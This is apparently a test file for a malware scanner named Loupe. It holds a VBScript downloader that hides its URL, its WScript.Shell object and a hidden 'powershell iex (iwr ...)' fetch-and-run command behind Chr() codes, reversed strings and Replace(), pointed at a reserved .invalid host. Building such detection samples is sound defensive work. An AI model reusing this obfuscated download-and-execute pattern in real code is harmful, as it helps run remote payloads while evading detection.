' === Loupe Test File: VBScript downloader hidden in Chr(), StrReverse and Replace ===
' HARMLESS test file: the host is on the reserved .invalid domain and nothing runs.
' VBScript string tricks Loupe has no decoder for: the URL is assembled from
' character codes, a reversed literal and a Replace() that strips junk.

Option Explicit
Dim u, sh
u = Chr(104) & Chr(116) & Chr(116) & Chr(112) & Chr(115) & Chr(58) & Chr(47) & Chr(47) & StrReverse("dilavni.elpmaxe.sdaolnwod") & Replace("/s@ta@ge@2.p@s1", "@", "")
Set sh = CreateObject(StrReverse("llehS.tpircSW"))
sh.Run StrReverse("eliforPoN- llehsrewop") & " -c ""iex (iwr '" & u & "')""", 0, False
